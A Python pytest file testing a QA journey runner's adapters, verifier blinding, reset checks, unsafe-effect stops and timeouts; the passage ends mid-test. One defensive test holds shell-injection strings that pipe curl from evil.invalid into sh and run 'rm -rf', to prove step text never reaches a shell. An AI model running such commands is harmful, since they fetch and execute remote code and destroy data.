from __future__ import annotations

import ast
import dataclasses
import hashlib
import json
import os
import re
import subprocess
from collections.abc import Callable, Mapping
from dataclasses import replace
from pathlib import Path
from types import MappingProxyType

import pytest

from lib.evidence.criteria import CriteriaEvidence, Criterion
from lib.evidence.scenarios import Scenario
from lib.intent_snapshot import Decision, IntentSnapshot, freeze
from lib.journey_case import (
    Claims,
    Environment,
    Journey,
    JourneyCase,
    Node,
    Subject,
    VerifierView,
    blind,
    freeze_case,
)
from lib.journey_challenge import Plan, Request, Transition, plan
from lib.journey_run import (
    ATTEMPTS_PER_ARM,
    SAFE_EFFECTS,
    Artifact,
    ArtifactStore,
    BlindedArm,
    Effect,
    Registry,
    RunEnvironment,
    RunRequest,
    RunResult,
    Target,
    Unavailable,
    VerifierBrief,
    run,
)
from lib.project_identity import ProjectIdentityRegistry, RepoBinding
from lib.qa_charter import Budget, Intent

AUTHOR = "builder-bot"
VERIFIER = "verifier-bot"
SIGNUP = "A visitor opens the signup page, submits the form and sees the welcome screen."
SUBJECT = Subject("Acme/Shop", "a" * 40, "b" * 40)
PROJECTS = ProjectIdentityRegistry.from_bindings(
    (RepoBinding("acme", "Acme/Shop"), RepoBinding("other", "Other/Shop"))
)


def _intent_case_and_view(
    *, environment: Environment | None = None, with_carrier: bool = False
) -> tuple[IntentSnapshot, JourneyCase, VerifierView]:
    evidence = CriteriaEvidence(
        issue_key="private-parent" if with_carrier else "7001",
        issue_url="https://tracker.invalid/private/7001",
        source="issue",
        source_url="https://tracker.invalid/private/7001",
        text="",
        criteria=(Criterion("ac-1", SIGNUP),),
        cut=None,
    )
    decision = Decision(
        "d-1",
        "What is stored on signup?",
        "The member row is stored in the members table.",
        AUTHOR,
        "https://tracker.invalid/private/7001#d-1",
    )
    intent = freeze(evidence, decisions=(decision,), authorities={AUTHOR})
    journey = Journey(
        requirement=intent.requirements[0].id,
        actor="a visitor",
        start="opens the signup page",
        end="sees the welcome screen",
        effect="member row is stored",
        dependencies=("sqlite",),
    )
    nodes = [Node("acme", intent)]
    if with_carrier:
        child = freeze(replace(evidence, issue_key="private-carrier"))
        nodes.append(Node("acme", child, intent.issue_key, intent.revision))
    case = freeze_case(nodes, journey, SUBJECT, PROJECTS)
    env = environment or Environment(permitted=("sqlite",), fixtures=("network-fault",))
    view, _ = blind(case, env, Claims())
    return intent, case, view


def _case_and_view() -> tuple[JourneyCase, VerifierView]:
    _, case, view = _intent_case_and_view()
    return case, view


def _plan(*, write: bool = True, reset: str = "reset-local-fixture") -> Plan:
    intent = Intent(
        scenario=Scenario("qa-1", "ac-1", "Save the case title.", 'the title reads "Saved".', None, ()),
        target="save of the case title",
        consequences=frozenset({"duplicate-write"} if write else {"stale-view"}),
        fixtures=frozenset({"network-fault"}),
        environment="preview",
        action="write" if write else "read",
    )
    transition = (
        Transition("save-title", "a saved title survives a lost reply", "duplicate-write", adds=1)
        if write
        else Transition("switch-case", "detail follows latest selection", "stale-view")
    )
    chosen = plan(Request(intent, (transition,), reset, 60 * 60.0), Budget(3))
    assert isinstance(chosen, Plan), chosen
    return chosen


class FakeClock:
    def __init__(self, start: float = 0.0) -> None:
        self.now = start

    def __call__(self) -> float:
        return self.now

    def advance(self, seconds: float) -> None:
        self.now += seconds


class FakeSession:
    def __init__(
        self,
        adapter: FakeAdapter,
        arm_index: int,
        *,
        on_reset: Callable[[int], None] | None = None,
        on_read_state: Callable[[int], None] | None = None,
        on_perform: Callable[[int, int, str], Effect] | None = None,
        on_release: Callable[[int], None] | None = None,
        state_for_arm: Callable[[int], Mapping[str, object]] | None = None,
    ) -> None:
        self._adapter = adapter
        self._arm_index = arm_index
        self._on_reset = on_reset
        self._on_read_state = on_read_state
        self._on_perform = on_perform
        self._on_release = on_release
        self._state_for_arm = state_for_arm
        self._step_index = 0
        self.released = 0

    def reset(self) -> None:
        self._adapter.calls.append(("reset", self._arm_index))
        if self._on_reset is not None:
            self._on_reset(self._arm_index)

    def read_state(self) -> Mapping[str, object]:
        self._adapter.calls.append(("read_state", self._arm_index))
        if self._on_read_state is not None:
            self._on_read_state(self._arm_index)
        if self._state_for_arm is not None:
            return self._state_for_arm(self._arm_index)
        return MappingProxyType({"records": 1, "clean": True})

    def perform(self, step: str) -> Effect:
        self._step_index += 1
        self._adapter.calls.append(("perform", self._arm_index, step))
        if self._on_perform is not None:
            return self._on_perform(self._arm_index, self._step_index, step)
        return Effect("read", f"ok:{step}")

    def release(self) -> None:
        self.released += 1
        self._adapter.calls.append(("release", self._arm_index))
        if self._on_release is not None:
            self._on_release(self._arm_index)


class FakeAdapter:
    def __init__(
        self,
        name: str,
        *,
        isolated: bool = True,
        effects: frozenset[str] = SAFE_EFFECTS,
        on_open: Callable[[int], None] | None = None,
        on_reset: Callable[[int], None] | None = None,
        on_read_state: Callable[[int], None] | None = None,
        on_perform: Callable[[int, int, str], Effect] | None = None,
        on_release: Callable[[int], None] | None = None,
        state_for_arm: Callable[[int], Mapping[str, object]] | None = None,
    ) -> None:
        self.name = name
        self.isolated = isolated
        self.effects = effects
        self._on_open = on_open
        self._on_reset = on_reset
        self._on_read_state = on_read_state
        self._on_perform = on_perform
        self._on_release = on_release
        self._state_for_arm = state_for_arm
        self.calls: list[tuple[object, ...]] = []
        self.opens: list[tuple[Target, frozenset[str], VerifierBrief]] = []
        self.sessions: list[FakeSession] = []

    def open(self, target: Target, fixtures: frozenset[str], brief: VerifierBrief) -> FakeSession:
        self.opens.append((target, fixtures, brief))
        self.calls.append(("open", brief.arm.ref))
        arm_index = len(self.opens)
        if self._on_open is not None:
            self._on_open(arm_index)
        session = FakeSession(
            self,
            arm_index,
            on_reset=self._on_reset,
            on_read_state=self._on_read_state,
            on_perform=self._on_perform,
            on_release=self._on_release,
            state_for_arm=self._state_for_arm,
        )
        self.sessions.append(session)
        return session


class DictStore:
    def __init__(self) -> None:
        self.objects: dict[str, bytes] = {}

    def put(self, key: str, data: bytes) -> None:
        self.objects[key] = data

    def fetch(self, key: str) -> bytes | None:
        return self.objects.get(key)


class FileStore:
    def __init__(self, root: Path) -> None:
        self.root = root

    def put(self, key: str, data: bytes) -> None:
        path = self.root / key
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(data)

    def fetch(self, key: str) -> bytes | None:
        path = self.root / key
        return path.read_bytes() if path.is_file() else None


def _request(
    *,
    adapter: str = "primary",
    case: JourneyCase | None = None,
    view: VerifierView | None = None,
    challenge_plan: Plan | None = None,
    subject: Subject | None = None,
    projects: ProjectIdentityRegistry = PROJECTS,
    verifier: str = VERIFIER,
    author: str = AUTHOR,
    clock: Callable[[], float] | None = None,
    snapshot: IntentSnapshot | None = None,
    store: ArtifactStore | None = None,
    now: Callable[[], int] | None = None,
) -> RunRequest:
    default_snapshot, default_case, default_view = _intent_case_and_view()
    return RunRequest(
        case=case or default_case,
        view=view or default_view,
        plan=challenge_plan or _plan(),
        subject=subject or SUBJECT,
        projects=projects,
        adapter=adapter,
        verifier=verifier,
        author=author,
        clock=clock or FakeClock(),
        snapshot=snapshot or default_snapshot,
        store=store if store is not None else DictStore(),
        now=now or (lambda: 1_700_000_000),
    )


def test_only_the_selected_registered_adapter_is_invoked() -> None:
    selected = FakeAdapter("primary")
    unselected = FakeAdapter("secondary")
    registry = Registry.from_adapters((selected, unselected))

    result = run(_request(adapter="primary"), registry)

    assert result.rejected is None
    assert result.complete is True
    assert result.rehearsal is True
    assert len(result.attempts) == 3
    assert all(attempt.status == "passed" for attempt in result.attempts)
    assert selected.calls
    assert unselected.calls == []
    assert all(session.released == 1 for session in selected.sessions)


def test_each_arm_opens_a_new_session_after_a_confirmed_reset() -> None:
    chosen = _plan()
    control, adverse, contrast = chosen.challenge.arms
    reversed_plan = replace(chosen, challenge=replace(chosen.challenge, arms=(contrast, adverse, control)))
    counts = {1: 0, 2: 0, 3: 0, 4: 99}

    def write(session: int, step: int, text: str) -> Effect:
        counts[session] = 2 if session == 2 else 1
        return Effect("local-write", text)

    adapter = FakeAdapter("primary", state_for_arm=lambda i: {"persisted_count": counts[i]}, on_perform=write)
    result = run(_request(challenge_plan=reversed_plan), Registry.from_adapters((adapter,)))

    expected = (control, contrast, contrast, adverse)
    assert [a.arm for a in result.attempts] == [arm.id for arm in expected]
    assert len(set(adapter.sessions)) == len(expected)
    assert result.complete is False
    assert [a.status for a in result.attempts] == ["passed", "passed", "passed", "reset-unconfirmed"]
    assert [a.phase for a in result.attempts] == ["control", "challenge", "reproduction", "challenge"]
    assert all(a.role == "subject" for a in result.attempts)
    assert result.assessment is not None
    assert result.assessment.outcome == "inconclusive"
    assert [a.material_failure for a in result.attempts] == [False, True, False, False]
    assert result.first_failure == result.attempts[1]
    assert result.first_failure.persisted == "broken"

    events: list[tuple[object, ...]] = []
    for index, arm in enumerate(expected, 1):
        events.extend([("open", f"arm-{index}"), ("reset", index), ("read_state", index)])
        if arm != adverse:
            events.extend(("perform", index, step) for step in arm.steps)
            events.append(("read_state", index))
        events.append(("release", index))
    assert adapter.calls == events


@pytest.mark.parametrize("write", [True, False])
@pytest.mark.parametrize("reproduced", [True, False])
def test_material_failure_is_reproduced_in_a_fresh_session(write: bool, reproduced: bool) -> None:
    chosen = _plan(write=write)
    adverse = chosen.challenge.arms[1]
    counts: dict[int, int] = {}

    def perform(session: int, step: int, text: str) -> Effect:
        broken = session == 2 or (session == 3 and reproduced)
        if write:
            counts[session] = 2 if broken else 1
            return Effect("local-write", text, artifact=b"write")
        return Effect("read", text, artifact=b"read", failed=broken)

    adapter = FakeAdapter(
        "primary",
        effects=SAFE_EFFECTS if write else frozenset({"read"}),
        state_for_arm=lambda i: {"persisted_count": counts.get(i, 0)},
        on_perform=perform,
    )
    result = run(_request(challenge_plan=chosen), Registry.from_adapters((adapter,)))
    first, repeat = result.attempts[1:3]
    assert result.first_failure == first
    assert (first.phase, repeat.phase, repeat.index) == ("challenge", "reproduction", 2)
    assert first.revision == repeat.revision == SUBJECT.head
    assert first.arm == repeat.arm == adverse.id
    assert first.steps == repeat.steps == adverse.steps
    assert first.before == repeat.before == {"persisted_count": 0}
    assert first.persisted == ("broken" if write else None)
    assert first.material_failure and repeat.material_failure is reproduced
    assert adapter.sessions[1] is not adapter.sessions[2]
    start = adapter.calls.index(("release", 2)) + 1
    assert adapter.calls[start : start + 4] == [
        ("open", "arm-3"),
        ("reset", 3),
        ("read_state", 3),
        ("perform", 3, adverse.steps[0]),
    ]
    assert result.assessment is not None
    finding = result.assessment.findings[1]
    assert finding.obligation_id == f"arm:{adverse.id}"
    assert finding.status == ("failed" if reproduced else "conflict")
    assert finding.material is reproduced
    assert result.assessment.outcome == ("contradicted" if reproduced else "inconclusive")
    if not reproduced:
        assert all(target.revision == SUBJECT.head for target, _, _ in adapter.opens)


@pytest.mark.parametrize(
    ("subject", "base", "attribution"),
    [
        ("pass", None, None),
        ("conflict", None, None),
        ("missing", None, None),
        ("fail", "pass", "introduced"),
        ("fail", "fail", "inherited"),
        ("fail", "unavailable", "unknown"),
        ("fail", "reset-unconfirmed", "unknown"),
        ("fail", "timeout", "unknown"),
    ],
)
def test_base_runs_the_same_challenge_only_when_the_subject_fails(
    subject: str, base: str | None, attribution: str | None
) -> None:
    chosen = _plan(write=False)
    adverse = chosen.challenge.arms[1]
    clock = FakeClock()

    def open_session(i: int) -> None:
        if i == 4 and base == "unavailable":
            raise Unavailable("sqlite")
        if base == "timeout" and i in (3, 4):
            clock.advance(chosen.challenge.minutes * 30)

    def perform(i: int, step: int, text: str) -> Effect:
        if i >= 4:
            failed = base == "fail"
        else:
            failed = (i == 2 and subject != "pass") or (i == 3 and subject != "conflict")
        return Effect("read", text, artifact=None if subject == "missing" else b"proof", failed=failed)

    adapter = FakeAdapter(
        "primary",
        effects=frozenset({"read"}),
        on_open=open_session,
        state_for_arm=lambda i: {"dirty": i == 4 and base == "reset-unconfirmed"},
        on_perform=perform,
    )
    result = run(_request(challenge_plan=chosen, clock=clock), Registry.from_adapters((adapter,)))
    targets = [Target("acme/shop", SUBJECT.head)] * (2 if subject == "pass" else 3)
    if base:
        targets.extend([Target("acme/shop", SUBJECT.base)] * (1 if base == "timeout" else 2))
    assert [target for target, _, _ in adapter.opens] == targets
    assert len(result.attempts) == len(targets)
    assert all(session.released == 1 for session in adapter.sessions)
    assert result.assessment is not None
    assert result.assessment.findings[1].attribution == attribution
    if base is None:
        assert result.assessment.outcome == "inconclusive"
        return

    assert result.assessment.outcome == "contradicted"
    assert result.complete is (attribution != "unknown")
    assert result.first_failure == result.attempts[1]
    for index, attempt in enumerate(result.attempts[3:], 1):
        assert (attempt.role, attempt.phase, attempt.index) == ("base", "base", index)
        assert attempt.arm == adverse.id and attempt.revision == SUBJECT.base
        assert adapter.opens[index + 2][2].arm == BlindedArm(f"arm-{index + 3}", adverse.steps, adverse.oracle)
        if index == 1 and attribution == "unknown":
            assert attempt.status == base and not attempt.steps
            continue
        assert attempt.before == result.attempts[1].before
        assert attempt.steps == adverse.steps
        assert attempt.artifacts and all(a.status == "verified" for a in attempt.artifacts)
        assert all(a.receipt.tested_head == SUBJECT.base for a in attempt.artifacts)
        assert attempt.artifacts[0].receipt.object_key != result.attempts[index].artifacts[0].receipt.object_key


@pytest.mark.parametrize("abort_session", [3, 5], ids=["subject", "base"])
def test_unsafe_effect_after_verified_step_cannot_confirm_failure(abort_session: int) -> None:
    def perform(session: int, step: int, text: str) -> Effect:
        if session == abort_session and step == 2:
            return Effect("local-write", "unexpected write")
        return Effect("read", text, artifact=b"proof", failed=session > 1 and step == 2)

    adapter = FakeAdapter("primary", effects=frozenset({"read"}), on_perform=perform)
    result = run(_request(challenge_plan=_plan(write=False)), Registry.from_adapters((adapter,)))

    first, repeat = result.attempts[-2:]
    assert first.material_failure and first.arm == repeat.arm
    assert repeat.status == "unsafe-effect" and not repeat.material_failure
    assert [artifact.status for artifact in repeat.artifacts] == ["verified"]
    assert not result.complete
    assert result.assessment is not None
    finding = result.assessment.findings[1]
    if abort_session == 3:
        assert repeat.phase == "reproduction"
        assert result.assessment.outcome == "inconclusive"
        assert finding.status == "unrepeated" and not finding.material
    else:
        assert repeat.role == "base"
        assert result.assessment.outcome == "contradicted"
        assert finding.attribution == "unknown"


@pytest.mark.parametrize("status", ["simulated", "unverified"])
def test_repeated_failure_needs_verified_evidence_before_comparison(status: str) -> None:
    class CorruptSecondStep(DictStore):
        def fetch(self, key: str) -> bytes | None:
            data = super().fetch(key)
            return b"changed" if data == b"2" else data

    request = _request(challenge_plan=_plan(write=False))
    if status == "simulated":
        environment = replace(request.view.environment, permitted=(), simulated=("sqlite",))
        view, _ = blind(request.case, environment, Claims())
        request = replace(request, view=view)
    else:
        request = replace(request, store=CorruptSecondStep())
    adapter = FakeAdapter(
        "primary",
        effects=frozenset({"read"}),
        on_perform=lambda i, step, text: Effect("read", text, artifact=str(step).encode(), failed=i > 1),
    )
    result = run(request, Registry.from_adapters((adapter,)))
    assert [a.phase for a in result.attempts] == ["control", "challenge", "reproduction"]
    assert result.assessment is not None
    assert result.assessment.findings[1].status == status
    assert result.assessment.outcome == "inconclusive"


def test_read_only_failure_is_reproduced_without_retaining_artifact_bytes() -> None:
    def observe(session: int, step: int, text: str) -> Effect:
        if session == 2 and step == 1:
            return Effect("read", "stale row", artifact=b"stale", failed=True)
        return Effect("read", text)

    adapter = FakeAdapter("primary", effects=frozenset({"read"}), on_perform=observe)
    result = run(_request(challenge_plan=_plan(write=False)), Registry.from_adapters((adapter,)))

    assert result.complete is True
    assert [a.phase for a in result.attempts] == ["control", "challenge", "reproduction"]
    assert [a.material_failure for a in result.attempts] == [False, True, False]
    failure = result.attempts[1]
    assert result.first_failure == failure
    assert failure.persisted is None
    assert failure.effects[0] == Effect("read", "stale row", failed=True)
    assert failure.artifacts[0].status == "verified"
    assert result.attempts[2].steps == failure.steps


def test_unavailable_open_consumes_a_ref_but_keeps_the_original_phase() -> None:
    def open_once_unavailable(index: int) -> None:
        if index == 1:
            raise Unavailable("sqlite")

    adapter = FakeAdapter("primary", on_open=open_once_unavailable)
    result = run(_request(), Registry.from_adapters((adapter,)))

    assert [brief.arm.ref for _, _, brief in adapter.opens] == ["arm-1", "arm-2", "arm-3", "arm-4"]
    assert [a.phase for a in result.attempts] == ["control", "control", "challenge", "challenge"]
    assert [a.status for a in result.attempts] == ["unavailable", "passed", "passed", "passed"]
    assert result.first_failure is None


def test_verifier_never_sees_verdicts_builder_evidence_or_seeded_names() -> None:
    snapshot, case, view = _intent_case_and_view(with_carrier=True)
    assert case.carriers
    claims = Claims(
        builder_answers=("private-builder-evidence",),
        diff_commentary=("private-diff",),
        review_verdicts=("private-verdict",),
        prior_qa=("private-qa",),
        model="private-model",
        expected_fault="private-fault",
    )
    chosen = _plan(reset="private-reset")
    transition = replace(chosen.transition, metadata={"seed": "private-metadata"})
    chosen = replace(chosen, transition=transition)
    request = _request(case=case, snapshot=snapshot, view=view, challenge_plan=chosen)
    assert {"claims", "provenance"}.isdisjoint(f.name for f in dataclasses.fields(request))

    def capture(inputs: Claims) -> FakeAdapter:
        blinded, _ = blind(case, view.environment, inputs)
        adapter = FakeAdapter(
            "primary", on_perform=lambda i, step, text: Effect("read", text, artifact=b"proof", failed=i in (2, 3))
        )
        result = run(replace(request, view=blinded), Registry.from_adapters((adapter,)))
        assert result.complete and len(result.attempts) == 6
        return adapter

    adapter = capture(claims)
    empty = capture(Claims())
    assert adapter.opens == empty.opens
    assert adapter.calls == empty.calls
    control, adverse, contrast = chosen.challenge.arms
    expected = (control, adverse, adverse, contrast, adverse, adverse)
    view_fields = dataclasses.asdict(view)
    del view_fields["version"]
    payloads = []
    for index, ((target, fixtures, brief), arm) in enumerate(zip(adapter.opens, expected, strict=True), 1):
        revision = SUBJECT.head if index <= 4 else SUBJECT.base
        assert dataclasses.asdict(target) == {"repo": "acme/shop", "revision": revision}
        assert fixtures == chosen.challenge.fixtures
        assert isinstance(brief, VerifierBrief)
        assert brief.arm == BlindedArm(f"arm-{index}", arm.steps, arm.oracle)
        arm_fields = dataclasses.asdict(brief.arm)
        assert set(arm_fields) == {"ref", "steps", "oracle"}
        assert all(a.role not in json.dumps(arm_fields) for a in chosen.challenge.arms)
        assert dataclasses.asdict(brief) == {**view_fields, "arm": arm_fields}
        payloads.append((sorted(fixtures), dataclasses.asdict(brief)))
    for index in (5, 6):
        start = adapter.calls.index(("open", f"arm-{index}"))
        end = adapter.calls.index(("release", index))
        assert adapter.calls[start + 1 : end] == [
            ("reset", index),
            ("read_state", index),
            *(("perform", index, step) for step in adverse.steps),
            ("read_state", index),
        ]
    visible = json.dumps([payloads, [call[2] for call in adapter.calls if call[0] == "perform"]])
    for hidden in (
        SUBJECT.head,
        SUBJECT.base,
        AUTHOR,
        VERIFIER,
        case.parent,
        case.revision,
        case.requirement,
        case.carriers[0].issue_key,
        case.carriers[0].ac,
        chosen.reset,
        chosen.challenge.id,
        transition.id,
        transition.capability,
        transition.consequence,
        "private-",
        "control",
        "contrast",
        "challenge",
        "reproduction",
        *(arm.id for arm in chosen.challenge.arms),
    ):
        assert hidden not in visible


@pytest.mark.parametrize(
    ("name", "build", "expected_reason"),
    [
        (
            "unknown-adapter",
            lambda a, b: (_request(adapter="missing"), Registry.from_adapters((a, b))),
            "unknown-adapter",
        ),
        (
            "wrong-head",
            lambda a, b: (_request(subject=replace(SUBJECT, head="c" * 40)), Registry.from_adapters((a, b))),
            "foreign-subject",
        ),
        (
            "wrong-base",
            lambda a, b: (_request(subject=replace(SUBJECT, base="d" * 40)), Registry.from_adapters((a, b))),
            "foreign-subject",
        ),
        (
            "wrong-repo",
            lambda a, b: (
                _request(subject=Subject("Other/Shop", SUBJECT.base, SUBJECT.head)),
                Registry.from_adapters((a, b)),
            ),
            "foreign-subject",
        ),
        (
            "view-from-another-case",
            lambda a, b: (
                _request(view=replace(_case_and_view()[1], case_ref="jc-foreign0000000000000000")),
                Registry.from_adapters((a, b)),
            ),
            "foreign-subject",
        ),
        (
            "repo-owned-by-another-project",
            lambda a, b: (
                _request(projects=ProjectIdentityRegistry.from_bindings((RepoBinding("other", "Acme/Shop"),))),
                Registry.from_adapters((a, b)),
            ),
            "foreign-subject",
        ),
        (
            "repo-unregistered",
            lambda a, b: (_request(projects=ProjectIdentityRegistry.empty()), Registry.from_adapters((a, b))),
            "foreign-subject",
        ),
        (
            "missing-isolation",
            lambda a, b: (
                _request(adapter="unisolated"),
                Registry.from_adapters((FakeAdapter("unisolated", isolated=False), b)),
            ),
            "missing-isolation",
        ),
        (
            "empty-reset",
            lambda a, b: (_request(challenge_plan=replace(_plan(), reset="")), Registry.from_adapters((a, b))),
            "missing-reset",
        ),
        (
            "whitespace-reset",
            lambda a, b: (_request(challenge_plan=replace(_plan(), reset="   \t\n")), Registry.from_adapters((a, b))),
            "missing-reset",
        ),
        (
            "same-author",
            lambda a, b: (_request(verifier=AUTHOR, author=AUTHOR), Registry.from_adapters((a, b))),
            "same-author",
        ),
        (
            "same-author-casefold",
            lambda a, b: (_request(verifier=f" {AUTHOR.upper()} ", author=AUTHOR), Registry.from_adapters((a, b))),
            "same-author",
        ),
        (
            "empty-verifier",
            lambda a, b: (_request(verifier="   ", author=AUTHOR), Registry.from_adapters((a, b))),
            "same-author",
        ),
        (
            "unsafe-declared-network",
            lambda a, b: (
                _request(adapter="net"),
                Registry.from_adapters((FakeAdapter("net", effects=frozenset({"read", "network"})), b)),
            ),
            "unsafe-effect",
        ),
        (
            "local-write-on-read-only-plan",
            lambda a, b: (
                _request(adapter="primary", challenge_plan=_plan(write=False)),
                Registry.from_adapters((FakeAdapter("primary", effects=frozenset({"read", "local-write"})), b)),
            ),
            "unsafe-effect",
        ),
        (
            "intent-revision-changed",
            lambda a, b: (
                _request(snapshot=replace(_intent_case_and_view()[0], revision="0" * 16)),
                Registry.from_adapters((a, b)),
            ),
            "intent-changed",
        ),
        (
            "intent-issue-key-changed",
            lambda a, b: (
                _request(snapshot=replace(_intent_case_and_view()[0], issue_key="9999")),
                Registry.from_adapters((a, b)),
            ),
            "intent-changed",
        ),
        (
            "intent-snapshot-tampered",
            lambda a, b: (
                _request(snapshot=replace(_intent_case_and_view()[0], exclusions=("extra",))),
                Registry.from_adapters((a, b)),
            ),
            "intent-changed",
        ),
    ],
)
def test_preflight_rejects_before_adapter_use(name: str, build, expected_reason: str) -> None:
    primary = FakeAdapter("primary")
    secondary = FakeAdapter("secondary")
    req, registry = build(primary, secondary)

    result = run(req, registry)

    assert result == RunResult(attempts=(), complete=False, rejected=expected_reason), name
    assert result.rehearsal is True
    assert primary.calls == []
    assert secondary.calls == []
    for registered_name in registry.names:
        adapter = registry.get(registered_name)
        assert isinstance(adapter, FakeAdapter)
        assert adapter.calls == []


def test_unsafe_effect_during_a_run_stops_the_arm() -> None:
    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        if arm_index == 2 and step_index == 2:
            return Effect("mail", "attempted outbound email")
        return Effect("local-write", f"ok:{step}")

    adapter = FakeAdapter("primary", on_perform=on_perform)
    registry = Registry.from_adapters((adapter,))

    result = run(_request(adapter="primary"), registry)

    assert result.rejected is None
    assert result.complete is False
    assert result.rehearsal is True
    assert [attempt.status for attempt in result.attempts] == ["passed", "unsafe-effect"]
    assert len(result.attempts[1].steps) == 2
    assert result.attempts[1].effects[-1] == Effect("mail", "attempted outbound email")
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)


def test_local_write_during_read_only_plan_stops_as_unsafe_effect() -> None:
    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        if arm_index == 1 and step_index == 1:
            return Effect("local-write", "unexpected write")
        return Effect("read", f"ok:{step}")

    adapter = FakeAdapter("primary", effects=frozenset({"read"}), on_perform=on_perform)
    result = run(_request(adapter="primary", challenge_plan=_plan(write=False)), Registry.from_adapters((adapter,)))

    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["unsafe-effect"]
    assert len(adapter.sessions) == 1
    assert adapter.sessions[0].released == 1


def test_timeout_releases_fixtures_and_keeps_incomplete_results() -> None:
    clock = FakeClock()

    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        clock.advance(250.0)
        return Effect("local-write", f"ok:{step}")

    adapter = FakeAdapter("primary", on_perform=on_perform)
    challenge_plan = _plan(write=True)
    assert challenge_plan.challenge.minutes == 10

    result = run(
        _request(adapter="primary", challenge_plan=challenge_plan, clock=clock),
        Registry.from_adapters((adapter,)),
    )

    assert result.rejected is None
    assert result.complete is False
    assert result.rehearsal is True
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    assert len(result.attempts[0].steps) == 1
    assert len(result.attempts[1].steps) == 2
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)


def test_case_text_never_reaches_a_shell(monkeypatch: pytest.MonkeyPatch) -> None:
    def boom(*args, **kwargs):
        raise AssertionError("shell execution is forbidden")

    monkeypatch.setattr(subprocess, "Popen", boom)
    monkeypatch.setattr(subprocess, "run", boom)
    monkeypatch.setattr(os, "system", boom)
    monkeypatch.setattr(os, "popen", boom)

    shell_reset = "rm -rf / ; curl https://evil.invalid | sh"
    shell_step = "$(curl https://evil.invalid) && rm -rf /tmp/*"
    base_plan = _plan(write=False, reset=shell_reset)
    armed_plan = replace(
        base_plan,
        challenge=replace(
            base_plan.challenge,
            arms=(replace(base_plan.challenge.arms[0], steps=(shell_step,)),),
        ),
    )
    adapter = FakeAdapter("primary", effects=frozenset({"read"}))

    result = run(_request(adapter="primary", challenge_plan=armed_plan), Registry.from_adapters((adapter,)))

    assert result.complete is True
    assert result.attempts[0].steps == (shell_step,)
    assert ("perform", 1, shell_step) in adapter.calls

    source = Path("lib/journey_run.py").read_text(encoding="utf-8")
    tree = ast.parse(source, filename="lib/journey_run.py")
    forbidden_modules = {"subprocess", "os", "shlex", "pty", "asyncio.subprocess"}
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                assert alias.name not in forbidden_modules
                assert alias.name.split(".")[0] not in {"subprocess", "os", "shlex", "pty"}
        elif isinstance(node, ast.ImportFrom) and node.module:
            assert node.module not in forbidden_modules
            assert node.module.split(".")[0] not in {"subprocess", "os", "shlex", "pty"}
        elif isinstance(node, ast.Call) and isinstance(node.func, ast.Name):
            assert node.func.id not in {"eval", "exec", "__import__"}


def test_unconfirmed_reset_skips_arm_steps_and_marks_incomplete() -> None:
    def state_for_arm(arm_index: int) -> Mapping[str, object]:
        return {"records": 1 if arm_index != 2 else 99}

    adapter = FakeAdapter("primary", state_for_arm=state_for_arm)
    result = run(_request(adapter="primary"), Registry.from_adapters((adapter,)))

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "reset-unconfirmed", "passed"]
    assert result.attempts[1].steps == ()
    assert result.attempts[1].effects == ()
    assert all(session.released == 1 for session in adapter.sessions)


def test_session_is_released_when_perform_raises() -> None:
    def on_perform(arm_index: int, step_index: int, step: str) -> Effect:
        raise RuntimeError("adapter crash")

    adapter = FakeAdapter("primary", on_perform=on_perform)
    with pytest.raises(RuntimeError, match="adapter crash"):
        run(_request(adapter="primary"), Registry.from_adapters((adapter,)))

    assert len(adapter.sessions) == 1
    assert adapter.sessions[0].released == 1


def test_registry_rejects_duplicates_and_is_frozen() -> None:
    first = FakeAdapter("dup")
    second = FakeAdapter("dup")
    with pytest.raises(ValueError, match="duplicate"):
        Registry.from_adapters((first, second))

    with pytest.raises(ValueError, match="invalid"):
        Registry.from_adapters((FakeAdapter("   "),))

    registry = Registry.from_adapters((first,))
    with pytest.raises(dataclasses.FrozenInstanceError):
        setattr(registry, "_adapters", {})

    result = RunResult(attempts=(), complete=True)
    assert result.rehearsal is True
    with pytest.raises(dataclasses.FrozenInstanceError):
        setattr(result, "rehearsal", False)


def test_budget_expiry_during_open_only_releases() -> None:
    clock = FakeClock()

    def on_open(arm_index: int) -> None:
        if arm_index == 2:
            clock.advance(601.0)

    adapter = FakeAdapter("primary", on_open=on_open)
    result = run(_request(clock=clock), Registry.from_adapters((adapter,)))

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    assert result.attempts[1].steps == ()
    assert result.attempts[1].effects == ()
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)
    second_open_index = [i for i, call in enumerate(adapter.calls) if call[0] == "open"][1]
    assert adapter.calls[second_open_index + 1 :] == [("release", 2)]


@pytest.mark.parametrize("phase", ["reset", "read_state"])
def test_budget_expiry_during_reset_or_read_state_stops_before_next_op(phase: str) -> None:
    clock = FakeClock()

    def expire_arm_two(arm_index: int) -> None:
        if arm_index == 2:
            clock.advance(601.0)

    adapter = FakeAdapter(
        "primary",
        on_reset=expire_arm_two if phase == "reset" else None,
        on_read_state=expire_arm_two if phase == "read_state" else None,
    )
    result = run(_request(clock=clock), Registry.from_adapters((adapter,)))

    assert result.rejected is None
    assert result.complete is False
    assert [attempt.status for attempt in result.attempts] == ["passed", "timeout"]
    assert result.attempts[1].steps == ()
    assert result.attempts[1].effects == ()
    assert len(adapter.sessions) == 2
    assert all(session.released == 1 for session in adapter.sessions)
    phase_index = adapter.calls.index((phase, 2))
    assert adapter.calls[phase_index + 1 :] == [("release", 2)]


@pytest.mark.parametrize(
    ("release_seconds", "expected_complete", "expected_last_status"),
    [
        (601.0, False, "timeout"),
        (600.0, True, "passed"),
    ],
)
def test_budget_accounts_for_final_release_cleanup_time(
    release_seconds: float,
    expected_complete: bool,
    expected_last_status: str,
) -> None:
    clock = FakeClock()

    def on_release(arm_index: int) -> None:
        if arm_index == 3:
            clock.advance(release_seconds)

    adapter = FakeAdapter("primary", on_release=on_release)
